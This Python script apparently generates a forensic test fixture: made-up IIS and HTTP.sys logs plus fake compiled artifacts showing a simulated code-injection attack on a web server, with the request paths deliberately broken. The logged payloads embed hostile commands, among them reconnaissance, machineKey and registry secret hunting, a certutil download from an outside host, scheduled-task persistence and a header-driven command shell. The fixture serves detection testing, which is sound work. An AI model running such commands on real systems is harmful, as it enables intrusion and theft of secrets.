#!/usr/bin/env python3
"""Write the fixture nemesiis: what an IIS server kept of injected code.

    scripts/nemesiis.py internal/evidencetest/testdata/nemesiis

It writes the files into the folder named, which exists, and their times
beside it, as <folder>.times.json. Every value is made up. No request works
as written: each path is far shorter than the flaw needs, has three of the
seven or eight steps of its traversal and names a component folder that
does not exist.
"""
import base64
import json
import struct
import sys

out = sys.argv[1]
LS = "\u2028"
OPEN, CLOSE = "\u201c", "\u201d"
SERVER = "192.0.2.20"
UA = ("Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)+AppleWebKit/537.36+(KHTML,+like+Gecko)"
      "+Chrome/142.0.0.0+Safari/537.36")
POC = "nemesiis-cve-2026-142748-poc"
FOLDERS = [
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_0123456789abcdef",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15805.0_none_89abcdef01234567",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.1_none_fedcba9876543210",
]


def path(statements, folder=FOLDERS[0]):
    """The path of a request that carries statements, as the server decodes it."""
    code = LS.join(["Shared Sub New()"] + statements + ["End Sub", "Sub R(__ctrl)", "#Const P=1", "#EndIf"])
    return "/:" + CLOSE + ",1)" + LS + code + "/.../.../.../Windows/WinSxS/" + folder + "/default.aspx"


def q(text):
    return OPEN + text + CLOSE


def run(program, arguments):
    return ["Dim p As New System.Diagnostics.Process()", "p.StartInfo.FileName=" + q(program),
            "p.StartInfo.Arguments=" + q(arguments), "p.Start()"]


def start(program, arguments):
    return ["System.Diagnostics.Process.Start(" + q(program) + "," + q(arguments) + ")"]


MARKER = ["Dim r=HttpContext.Current.Response", "r.AddHeader(" + q("X-NemesIIS") + "," + q("4f9a01bc") + ")",
          "r.Write(" + q("NEMESIIS-RCE:4f9a01bc-") + "&System.Environment.MachineName)", "r.Flush()", "r.End()"]
WHOAMI = run("cmd.exe", r"/c whoami > C:\Windows\TEMP\o_k3x9qa.txt 2>&1")
HOST = start("cmd.exe", r"/c hostname & ipconfig /all > C:\Windows\TEMP\o_m2p7vd.txt 2>&1")
KEYS = run("cmd.exe", r"/c reg query HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys /s"
           r" > C:\Windows\TEMP\o_c8w1ze.txt 2>&1")
APPCMD = start(r"C:\Windows\System32\inetsrv\appcmd.exe", "list config /section:system.web/machineKey")
FINDSTR = start("cmd.exe", r"/c findstr /s /i /m machineKey C:\inetpub\wwwroot\*.config")
FETCH = start("cmd.exe", r"/c certutil -urlcache -split -f http://198.51.100.200:8008/gp.exe C:\Windows\Temp\gp.exe")
TASK = start("cmd.exe", r"/c schtasks /create /tn WinWatchdog /tr C:\ProgramData\winsvc.exe /sc minute /mo 5 /f")
HEADER = ["System.Diagnostics.Process.Start(" + q("cmd.exe") + "," + q("/c ")
          + "&HttpContext.Current.Request.Headers(" + q("X-Cmd") + "))"]
ENCODED = start("powershell.exe", "-nop -w hidden -enc "
                + base64.b64encode("whoami /priv".encode("utf-16-le")).decode())
MARK = start("cmd.exe", "/c echo artex-7421")
TASKS = start("cmd.exe", "/c tasklist")
PORTS = start("cmd.exe", "/c netstat -ano")
USERS = start("cmd.exe", "/c net user")

A, B, C = "198.51.100.23", "203.0.113.77", "203.0.113.9"
V1, V2 = "192.0.2.14", "192.0.2.61"

rows = [
    ("13:58:02", "GET", "/", V1, UA, 200, 31),
    ("13:58:02", "GET", "/Content/site.css", V1, UA, 200, 4),
    ("13:58:03", "GET", "/favicon.ico", V1, UA, 404, 2),
    ("13:59:40", "GET", "/default.aspx", V2, UA, 200, 18),
    ("14:02:11", "GET", path(MARKER, FOLDERS[1]), A, POC, 404, 3),
    ("14:02:11", "GET", path(MARKER, FOLDERS[2]), A, POC, 404, 2),
    ("14:02:12", "GET", path(MARKER), A, POC, 200, 1840),
    ("14:10:27", "GET", "/Content/site.css", V2, UA, 304, 2),
    ("14:21:06", "GET", path(WHOAMI, FOLDERS[1]), B, None, 404, 2),
    ("14:21:07", "GET", path(WHOAMI), B, None, 500, 1612),
    ("14:21:09", "GET", "/o_k3x9qa.txt", B, None, 200, 6),
    ("14:21:31", "GET", path(HOST), B, None, 500, 1403),
    ("14:21:33", "GET", "/o_m2p7vd.txt", B, None, 200, 7),
    ("14:22:10", "GET", path(KEYS), B, None, 500, 1377),
    ("14:22:12", "GET", "/o_c8w1ze.txt", B, None, 200, 5),
    ("14:22:41", "GET", path(APPCMD), B, None, 500, 1290),
    ("14:23:15", "GET", path(FINDSTR), B, None, 500, 1338),
    ("14:24:50", "GET", "/", V1, UA, 200, 22),
    ("14:25:02", "GET", path(FETCH), B, None, 500, 1451),
    ("14:27:40", "GET", path(TASK), B, None, 500, 1296),
    ("14:28:05", "GET", path(HEADER), B, None, 500, 1310),
    ("14:28:19", "GET", path(HEADER), B, None, 500, 41),
    ("14:28:44", "GET", path(HEADER), B, None, 500, 38),
    ("14:29:30", "GET", path(ENCODED), B, None, 500, 1502),
    ("14:40:12", "GET", path(MARK), C, None, 500, 1288),
    ("14:40:19", "GET", path(TASKS), C, None, 500, 1304),
    ("14:40:26", "GET", path(PORTS), C, None, 500, 1299),
    ("14:40:31", "GET", path(USERS), C, None, 500, 1312),
    ("14:52:08", "GET", "/default.aspx", V1, UA, 200, 15),
]

log = ["#Software: Microsoft Internet Information Services 10.0", "#Version: 1.0", "#Date: 2026-12-09 13:58:02",
       "#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent)"
       " cs(Referer) sc-status sc-substatus sc-win32-status time-taken"]
for at, method, stem, client, agent, status, taken in rows:
    log.append(" ".join(["2026-12-09", at, SERVER, method, stem.replace(" ", "+"), "-", "443", "-", client,
                         agent or "-", "-", str(status), "0", "0", str(taken)]))
with open(out + "/u_ex261209.log", "w", encoding="utf-8", newline="") as f:
    f.write("\r\n".join(log) + "\r\n")


def raw(text):
    """A path as a client sends it, which the error log copies where HTTP.sys does not parse it."""
    return (text.replace("%", "%25").replace(" ", "%20").replace(LS, "%E2%80%A8")
            .replace(OPEN, "%E2%80%9C").replace(CLOSE, "%E2%80%9D"))


GROUP = start("cmd.exe", "/c net localgroup administrators")
STOP = start("cmd.exe", "/c taskkill /f /im w3wp.exe")
# The fields of a request of the error log after its time: the client and its port, the method,
# the target, the stream, the status, the site, the reason and the queue.
errors = [
    ("13:40:02", V2, 50112, "-", "-", "-", "-", "-", "Timer_ConnectionIdle", "-"),
    ("14:02:10", A, 41822, "GET", raw(path(MARKER, FOLDERS[1])), "-", "400", "-", "URL", "-"),
    ("14:20:58", B, 52011, "GET", raw(path(WHOAMI, FOLDERS[2])), "-", "400", "-", "URL", "-"),
    ("14:21:02", B, 52012, "GET", raw(path(WHOAMI, FOLDERS[2])), "-", "400", "-", "URL", "-"),
    ("14:31:40", B, 52290, "GET", raw(path(GROUP)), "-", "400", "-", "BadRequest", "-"),
    ("14:41:05", C, 40710, "GET", path(STOP).replace(" ", "+"), "3", "-", "1", "Connection_Abandoned_By_AppPool",
     "DefaultAppPool"),
]
rejected = ["#Software: Microsoft HTTP API 2.0", "#Version: 1.0", "#Date: 2026-12-09 13:40:02",
            "#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri streamid sc-status s-siteid"
            " s-reason s-queuename"]
for at, client, sent, method, target, stream, status, site, reason, queue in errors:
    version = "HTTP/1.1" if method != "-" else "-"
    rejected.append(" ".join(["2026-12-09", at, client, str(sent), SERVER, "443", version, method, target, stream,
                              status, site, reason, queue]))
with open(out + "/httperr1.log", "w", encoding="utf-8", newline="") as f:
    f.write("\r\n".join(rejected) + "\r\n")


def assembly(virtual):
    """A file of the shape of an assembly, which is none: it holds one user string."""
    text = virtual.encode("utf-16-le")
    length = len(text) + 1
    assert 0x80 <= length < 0x4000
    blob = bytes([0x80 | length >> 8, length & 0xff]) + text + b"\x01"
    head = b"MZ" + b"\x90\x00" + bytes(60) + b"PE\x00\x00" + bytes(124)
    meta = b"BSJB" + struct.pack("<HHI", 1, 1, 0) + struct.pack("<I", 12) + b"v4.0.30319\x00\x00"
    strings = b"#Strings\x00" + b"\x00<Module>\x00default_aspx\x00ASP\x00App_Web_default.aspx.cdcab7d2.kq3xw0ah.dll\x00HttpResponse\x00"
    return head + meta + strings + b"#US\x00" + b"\x00" + blob + bytes(16)


whoami = path(WHOAMI)
with open(out + "/App_Web_default.aspx.cdcab7d2.kq3xw0ah.dll", "wb") as f:
    f.write(assembly("~" + whoami))

compiled = ('<?xml version="1.0" encoding="utf-8"?>\r\n'
            '<preserve resultType="3" virtualPath="{0}" hash="ffffffffe1b0c9a4" filehash="2c7d09e5f1a3b680"'
            ' flags="110000" assembly="App_Web_default.aspx.cdcab7d2.kq3xw0ah" type="ASP.default_aspx">\r\n'
            '    <filedeps>\r\n        <filedep name="{0}" />\r\n    </filedeps>\r\n</preserve>')
escaped = whoami.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace('"', "&quot;")
with open(out + "/default.aspx.cdcab7d2.compiled", "w", encoding="utf-8-sig", newline="") as f:
    f.write(compiled.format(escaped))

source = ["'------------------------------------------------------------------------------",
          "' <auto-generated>", "'     This code was generated by a tool.", "' </auto-generated>",
          "'------------------------------------------------------------------------------", "",
          "Option Strict Off", "Option Explicit On", "", "Namespace ASP", "",
          "    Public Class default_aspx", "        Inherits Global.System.Web.UI.Page", "",
          '#ExternalSource("' + whoami + '",1)', "        Private Shared __initialized As Boolean",
          "#End ExternalSource", "    End Class", "End Namespace"]
with open(out + "/App_Web_default.aspx.cdcab7d2.kq3xw0ah.0.vb", "w", encoding="utf-8-sig", newline="") as f:
    f.write("\r\n".join(source) + "\r\n")

with open(out + "/o_k3x9qa.txt", "w", encoding="utf-8", newline="") as f:
    f.write("iis apppool\\defaultapppool\r\n")
with open(out + "/o_m2p7vd.txt", "w", encoding="utf-8", newline="") as f:
    f.write("WEB01\r\n\r\nWindows IP Configuration\r\n\r\n   Host Name . . . . . . . . . . . . : WEB01\r\n"
            "   Primary Dns Suffix  . . . . . . . : corp.example.com\r\n\r\nEthernet adapter Ethernet0:\r\n\r\n"
            "   IPv4 Address. . . . . . . . . . . : 192.0.2.20(Preferred)\r\n"
            "   Subnet Mask . . . . . . . . . . . : 255.255.255.0\r\n"
            "   Default Gateway . . . . . . . . . : 192.0.2.1\r\n")

times = {"u_ex261209.log": "2026-12-09T14:52:11Z", "httperr1.log": "2026-12-09T14:41:08Z", "App_Web_default.aspx.cdcab7d2.kq3xw0ah.dll": "2026-12-09T14:21:08Z",
         "default.aspx.cdcab7d2.compiled": "2026-12-09T14:21:08Z", "App_Web_default.aspx.cdcab7d2.kq3xw0ah.0.vb": "2026-12-09T14:21:07Z",
         "o_k3x9qa.txt": "2026-12-09T14:21:08Z", "o_m2p7vd.txt": "2026-12-09T14:21:32Z"}
with open(out + ".times.json", "w", encoding="utf-8") as f:
    json.dump(dict(sorted(times.items())), f, indent=2)
    f.write("\n")
